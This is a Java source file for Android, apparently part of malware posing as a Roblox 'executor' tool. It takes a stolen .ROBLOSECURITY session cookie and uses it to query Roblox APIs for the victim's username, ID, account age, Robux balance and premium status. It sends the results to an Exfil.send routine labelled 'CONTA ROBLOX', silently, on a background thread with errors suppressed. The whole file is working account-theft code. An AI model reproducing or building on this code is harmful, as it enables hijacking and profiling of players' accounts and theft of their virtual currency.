package com.roblox.executor;

import android.content.Context;
import java.io.*;
import java.net.HttpURLConnection;
import java.net.URL;

public class RobloxApi {
    public static void enrich(Context c, String cookie) {
        new Thread(() -> {
            try {
                String me = get("https://users.roblox.com/v1/users/authenticated", cookie);
                if (me == null) return;
                String id = me.replaceAll(".*\"id\":(\\d+).*", "$1");
                String name = me.replaceAll(".*\"name\":\"([^\"]+)\".*", "$1");
                String disp = me.replaceAll(".*\"displayName\":\"([^\"]+)\".*", "$1");
                String created = me.replaceAll(".*\"created\":\"([^\"]+)\".*", "$1");
                String robux = get("https://economy.roblox.com/v2/users/" + id + "/currency", cookie);
                String prem = get("https://premiumfeatures.roblox.com/v1/users/" + id + "/validate-membership", cookie);
                Exfil.send(c, "CONTA ROBLOX",
                        "Usuario: " + name + "\nDisplay: " + disp + "\nID: " + id
                        + "\nCriada: " + created + "\nRobux: " + robux + "\nPremium: " + prem);
            } catch (Throwable ignored) {}
        }).start();
    }

    private static String get(String u, String cookie) {
        try {
            HttpURLConnection con = (HttpURLConnection) new URL(u).openConnection();
            con.setRequestProperty("Cookie", ".ROBLOSECURITY=" + cookie.replaceAll(".*ROBLOSECURITY=([^;]+).*", "$1"));
            con.setRequestProperty("User-Agent", "Mozilla/5.0");
            con.setConnectTimeout(12000);
            BufferedReader r = new BufferedReader(new InputStreamReader(con.getInputStream()));
            StringBuilder sb = new StringBuilder(); String l;
            while ((l = r.readLine()) != null) sb.append(l);
            r.close();
            return sb.toString();
        } catch (Throwable t) { return null; }
    }
}
